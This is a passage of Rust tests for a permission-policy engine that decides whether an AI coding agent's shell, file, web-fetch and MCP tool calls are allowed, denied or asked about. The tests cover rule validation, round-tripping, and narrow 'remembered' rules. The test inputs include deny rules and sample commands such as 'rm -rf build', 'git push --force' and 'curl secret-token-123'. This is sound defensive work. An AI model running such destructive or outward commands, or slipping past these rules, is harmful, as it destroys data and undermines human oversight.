    invalid("[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Read'\ncommand = 'git push'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\npath = 'src/**'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Edit'\npath = '../x'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\ncommand = 'git pu*'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\ncommand = '*'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\nclass = 'deploy'\ncommand = 'x'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\nmcp = 'telegram'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\nscope = 'everywhere'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\nsource = 'builtin'\n");
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\nexpires = 2027-01-01T00:00:00\n");
    invalid("[[rule]]\nid = 'x'\naction = 'allow'\ntool = 'Bash'\nsource = 'remembered'\n");
    invalid(
        "[[rule]]\nid = 'x'\naction = 'allow'\ntool = 'Bash'\ncommand = 'git'\nsource = 'remembered'\n",
    );
    invalid("[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\nmatch = [{ path = 'a' }]\n");

    let e = load_err(
        "version = 1\n[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\ncommand = 'git push'\nmatch = ['git status']\n",
    );
    assert!(
        matches!(
            e,
            PolicyError::Example {
                list: "match",
                index: 0,
                ..
            }
        ),
        "{e}"
    );
    let e = load_err(
        "version = 1\n[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\ncommand = 'git push'\nnot_match = ['git status', 'git -C . push']\n",
    );
    assert!(
        matches!(
            e,
            PolicyError::Example {
                list: "not_match",
                index: 1,
                ..
            }
        ),
        "{e}"
    );
    let e = load_err(
        "version = 1\n[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\n\n[[rule]]\nid = 'x'\naction = 'ask'\ntool = 'Read'\n",
    );
    assert!(matches!(e, PolicyError::DuplicateRule { .. }), "{e}");
    assert!(matches!(
        load_err("version = 2\n"),
        PolicyError::Version { found: 2 }
    ));
    assert!(matches!(
        load_err("version = 1\n[[rule]]\nid = 'Bad Id'\naction = 'deny'\ntool = 'Bash'\n"),
        PolicyError::BadId
    ));
    assert!(matches!(
        load_err("version = 1\nrule = 3\n"),
        PolicyError::Syntax { .. }
    ));
    assert!(matches!(
        load_err(
            "version = 1\n[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\ncolour = 'red'\n"
        ),
        PolicyError::Syntax { .. }
    ));

    // A good rule before a bad one is not applied either.
    let (commands, mcp) = classifiers();
    let base = set(ALLOW_RM, &commands, &mcp);
    let before = base.clone();
    let result = base.with_toml(
        "version = 1\n[[rule]]\nid = 'good'\naction = 'deny'\ntool = 'Bash'\ncommand = 'rm'\n\n[[rule]]\nid = 'bad'\naction = 'allow'\nclass = 'deploy'\n",
        &commands,
        &mcp,
    );
    assert!(result.is_err());
    assert_eq!(base, before);
    assert!(!base.rules().iter().any(|r| r.id == "good"));
}

#[test]
fn errors_do_not_carry_the_command_text() {
    let e = load_err(
        "version = 1\n[[rule]]\nid = 'x'\naction = 'deny'\ntool = 'Bash'\ncommand = 'curl secret-token-123'\nmatch = ['ls secret-token-456']\n",
    );
    assert!(!e.to_string().contains("secret-token"), "{e}");
}

#[test]
fn files_round_trip() {
    let (commands, mcp) = classifiers();
    let text = format!(
        "version = 1\n{DENY_PUSH}\n{ALLOW_EDIT_SRC}\n{DENY_TG_42}\n{ALLOW_RM_LATER}\n{DENY_RM_S1_ALLOW_ALL}\n{ALLOW_RM_CODEX}\n{EXACT_CARGO_TEST}\n{ALLOW_DOCS}\n"
    );
    let first = match PolicySet::builtin().and_then(|b| b.with_toml(&text, &commands, &mcp)) {
        Ok(s) => s,
        Err(e) => panic!("{e}"),
    };
    let written = match first.to_toml() {
        Ok(t) => t,
        Err(e) => panic!("{e}"),
    };
    assert!(
        !written.contains("outward-ask"),
        "built-in rules are not written"
    );
    let second = match PolicySet::builtin().and_then(|b| b.with_toml(&written, &commands, &mcp)) {
        Ok(s) => s,
        Err(e) => panic!("{e}\n{written}"),
    };
    assert_eq!(first, second);
}

fn context() -> Context<'static> {
    Context {
        agent: "claude",
        project: Some(PROJECT),
        session: Some("s1"),
        now: NOW,
    }
}

fn remember_command(
    text: &str,
    action: Action,
) -> Result<Vec<navak_outbox::PolicyRule>, RememberError> {
    let (commands, _) = classifiers();
    let verdict = commands.classify(text, Shell::Posix);
    remember(
        &Request {
            context: context(),
            subject: Subject::Command {
                tool: "Bash",
                verdict: &verdict,
            },
        },
        action,
        Scope::Project(PROJECT.to_owned()),
    )
}

fn pattern_text(rules: &[navak_outbox::PolicyRule]) -> Vec<String> {
    rules
        .iter()
        .map(|r| match &r.pattern {
            Some(ArgPattern::Command(p)) => {
                format!("{}{}", p.to_text(), if p.exact { " $" } else { "" })
            }
            Some(ArgPattern::Path(p)) => p.clone(),
            other => format!("{other:?}"),
        })
        .collect()
}

#[test]
fn remember_proposes_the_narrowest_rule() {
    let ok = |text: &str, action: Action| match remember_command(text, action) {
        Ok(rules) => {
            assert!(rules.iter().all(|r| r.source == Source::Remembered));
            pattern_text(&rules)
        }
        Err(e) => panic!("{text}: {e}"),
    };
    assert_eq!(ok("cargo build --release", A), ["cargo build"]);
    assert_eq!(ok("gh pr view 12", A), ["gh pr view"]);
    assert_eq!(ok("git -C . status --short", A), ["git status"]);
    assert_eq!(ok("ls", A), ["ls $"]);
    assert_eq!(ok("ls -la /tmp", A), ["ls $"]);
    assert_eq!(
        ok("cargo build && cargo test", A),
        ["cargo build", "cargo test"]
    );
    assert_eq!(ok("cargo build && cargo build", A), ["cargo build"]);
    assert_eq!(ok("git status && git push --force", D), ["git push"]);
    assert_eq!(ok("bash -c 'rm -rf build'", D), ["rm $"]);

    assert_eq!(
        remember_command("git push", A),
        Err(RememberError::Outward("git_push".to_owned()))
    );
    assert_eq!(
        remember_command("git status && git push", A),
        Err(RememberError::Outward("git_push".to_owned()))
    );
    assert_eq!(
        remember_command("./build.sh", A),
        Err(RememberError::Unknown)
    );
    assert_eq!(remember_command("$X", A), Err(RememberError::Unknown));
    assert_eq!(remember_command("$X", D), Err(RememberError::Unreadable));
    assert!(remember_command("git push", Q).is_ok());
}

#[test]
fn remembered_rule_applies_and_stays_narrow() {
    let (commands, mcp) = classifiers();
    let rules = match remember_command("ls", A) {
        Ok(r) => r,
        Err(e) => panic!("{e}"),
    };
    let mut policy = set("", &commands, &mcp);
    for rule in rules.clone() {
        policy = match policy.with_rule(rule, &commands, &mcp) {
            Ok(p) => p,
            Err(e) => panic!("{e}"),
        };
    }
    // The same rule twice is kept once.
    for rule in rules {
        policy = match policy.with_rule(rule, &commands, &mcp) {
            Ok(p) => p,
            Err(e) => panic!("{e}"),
        };
    }
    assert_eq!(policy.rules().len(), 2);
    let decide_ls = |text: &str| {
        run(
            &policy,
            R::Sh(Box::leak(text.to_owned().into_boxed_str())),
            C::Default,
            &commands,
            &mcp,
        )
        .action
    };
    assert_eq!(decide_ls("ls"), A);
    assert_eq!(decide_ls("ls -la"), A);
    assert_eq!(decide_ls("ls /etc"), Q);
    assert_eq!(
        run(&policy, R::Sh("ls"), C::NoProject, &commands, &mcp).action,
        Q,
        "the rule was remembered for one project"
    );
    let written = match policy.to_toml() {
        Ok(t) => t,
        Err(e) => panic!("{e}"),
    };
    assert!(written.contains("source = \"remembered\""), "{written}");
    assert!(
        PolicySet::builtin()
            .and_then(|b| b.with_toml(&written, &commands, &mcp))
            .is_ok()
    );
}

#[test]
fn remember_paths_tools_and_mcp() {
    let (_, mcp) = classifiers();
    let path = |p: &'static str, project: Option<&'static str>, action: Action| {
        remember(
            &Request {
                context: Context {
                    project,
                    ..context()
                },
                subject: Subject::Path {
                    tool: "Edit",
                    path: p,
                },
            },
            action,
            Scope::All,
        )
        .map(|r| pattern_text(&r))
    };
    assert_eq!(
        path(r"SRC\Main.rs", Some(PROJECT), A),
        Ok(vec!["src/main.rs".to_owned()])
    );
    assert_eq!(
        path(r"D:\notes\x.md", Some(PROJECT), A),
        Ok(vec!["d:/notes/x.md".to_owned()])
    );
    assert_eq!(path("src/a.rs", None, A), Err(RememberError::Unknown));
    assert_eq!(
        path(r"\\.\pipe\x", Some(PROJECT), D),
        Err(RememberError::Unreadable)
    );

    let call = |tool: &'static str, action: Action| {
        let call = McpCall {
            server: "telegram",
            tool,
            arguments: None,
            hints: ToolHints::default(),
        };
        let verdict = mcp.classify(&call);
        remember(
            &Request {
                context: context(),
                subject: Subject::Mcp {
                    call,
                    class: verdict.class(),
                },
            },
            action,
            Scope::All,
        )
    };
    assert!(matches!(
        call("send_message", A),
        Err(RememberError::Outward(_))
    ));
    assert!(call("send_message", D).is_ok());
    match call("get_history", A) {
        Ok(rules) => assert!(matches!(
            &rules[0].target,
            navak_outbox::ToolTarget::Mcp { server, tool } if server == "telegram" && tool == "get_history"
        )),
        Err(e) => panic!("{e}"),
    }

    let fetch_args = json!({ "url": "https://docs.rs/serde" });
    let fetch = remember(
        &Request {
            context: context(),
            subject: Subject::Tool {
                tool: "WebFetch",
                arguments: fetch_args.as_object(),
                class: None,
            },
        },
        A,
        Scope::All,
    );
    match fetch {
        Ok(rules) => assert_eq!(
            rules[0].pattern,
            Some(ArgPattern::Fields(vec![(
                "url".to_owned(),
                "https://docs.rs/serde".to_owned()
            )]))
        ),
        Err(e) => panic!("{e}"),
    }
}

#[test]
fn builtin_rules_load() {
    match PolicySet::builtin() {
        Ok(set) => assert!(set.rules().iter().all(|r| r.source == Source::Builtin)),
        Err(e) => panic!("{e}"),
    }
}

#[test]
fn an_allow_rule_should_be_found_by_the_server_name_it_binds_to() {
    let (commands, mcp) = classifiers();
    let text = format!(
        "{ALLOW_TG_GET}{DENY_TG_42}[[rule]]\nid = 'a-any'\naction = 'allow'\nmcp = '*/read_file'\n"
    );
    let rules = set(&format!("!{text}"), &commands, &mcp);
    let binding = |server: &str| -> Vec<String> {
        rules
            .rules()
            .iter()
            .filter(|rule| rule.allows_mcp_server_by_name(server))
            .map(|rule| rule.id.clone())
            .collect()
    };

    // The allow rule names telegram; the deny rule does not allow, `*` names no server.
    assert_eq!(binding("telegram"), ["a-tg-get"]);
    assert_eq!(binding("docs"), Vec::<String>::new());
}
